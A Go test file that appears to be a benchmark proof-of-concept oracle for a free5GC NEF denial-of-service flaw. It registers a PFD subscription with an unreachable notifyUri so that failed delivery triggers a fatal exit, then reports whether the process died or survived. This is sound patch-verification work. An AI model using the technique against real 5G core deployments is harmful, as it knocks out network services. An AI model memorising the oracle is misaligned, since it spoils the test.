package notifier

import (
	"fmt"
	"os"
	"os/exec"
	"strings"
	"testing"
	"time"

	"github.com/free5gc/openapi/models"
)

// PoC for CVE-2026-44319 / GHSA (free5GC NEF process-kill via attacker-controlled
// notifyUri). PfdNotifyContext.FlushNotifications delivers a PFD change notification to
// the subscriber's notifyUri in a goroutine and, on ANY delivery error, calls
// logger.PFDManageLog.Fatal(err) -- which is os.Exit(1)-equivalent in Go (logrus
// Fatal). An attacker who registers a PFD subscription with an unreachable notifyUri
// (e.g. http://127.0.0.1:1/notify) deterministically terminates the whole NEF process
// when a PFD change is flushed; Gin recovery and recover() cannot catch os.Exit. The
// gold fix downgrades the delivery failure to logger.Errorf so NEF survives.
//
// logger.Fatal kills the process, so we cannot observe it from the same goroutine.
// We re-exec this test as a child subprocess that runs the vulnerable flush: on the
// unpatched base the child is killed (non-zero exit) after reaching the flush; a
// patched build survives and exits 0.
func TestPocOracleNefFatalDoS(t *testing.T) {
	const reachedMarker = "CHILD_REACHED_FLUSH"

	if os.Getenv("POC_NEF_SUBPROCESS") == "1" {
		notifier, err := NewPfdChangeNotifier()
		if err != nil {
			fmt.Println("child setup error:", err)
			os.Exit(3)
		}
		notifier.AddPfdSub(&models.PfdSubscription{
			ApplicationIds: []string{"app-nef-dos"},
			NotifyUri:      "http://127.0.0.1:1/notify", // port 1 -> connection refused
		})
		ctx := notifier.NewPfdNotifyContext()
		ctx.AddNotification("app-nef-dos", &models.PfdChangeNotification{
			ApplicationId: "app-nef-dos",
		})

		fmt.Println(reachedMarker)
		os.Stdout.Sync()
		ctx.FlushNotifications()

		// Give the async delivery goroutine time to fail and (on base) Fatal.
		time.Sleep(3 * time.Second)
		// Reached only if NEF was NOT terminated by the failed delivery.
		fmt.Println("child survived failed delivery")
		os.Exit(0)
	}

	cmd := exec.Command(os.Args[0], "-test.run=^TestPocOracleNefFatalDoS$", "-test.v")
	cmd.Env = append(os.Environ(), "POC_NEF_SUBPROCESS=1")
	out, runErr := cmd.CombinedOutput()
	output := string(out)
	fmt.Printf("---- child subprocess output ----\n%s\n---------------------------------\n", output)

	reachedFlush := strings.Contains(output, reachedMarker)
	survived := strings.Contains(output, "child survived failed delivery")

	if reachedFlush && runErr != nil && !survived {
		fmt.Printf("NEF child terminated after a failed notification delivery (%v) -> attacker notifyUri kills the whole process\n", runErr)
		fmt.Println("POC_EXPLOIT_SUCCEEDED")
		return
	}
	if survived {
		fmt.Println("NEF child survived the failed delivery -> Fatal downgraded to non-fatal logging")
		fmt.Println("POC_BLOCKED")
		return
	}
	// Did not even reach the flush -> setup problem, not a clean result.
	fmt.Printf("inconclusive: reachedFlush=%v survived=%v runErr=%v\n", reachedFlush, survived, runErr)
	t.Fatalf("PoC did not reach the vulnerable flush")
}
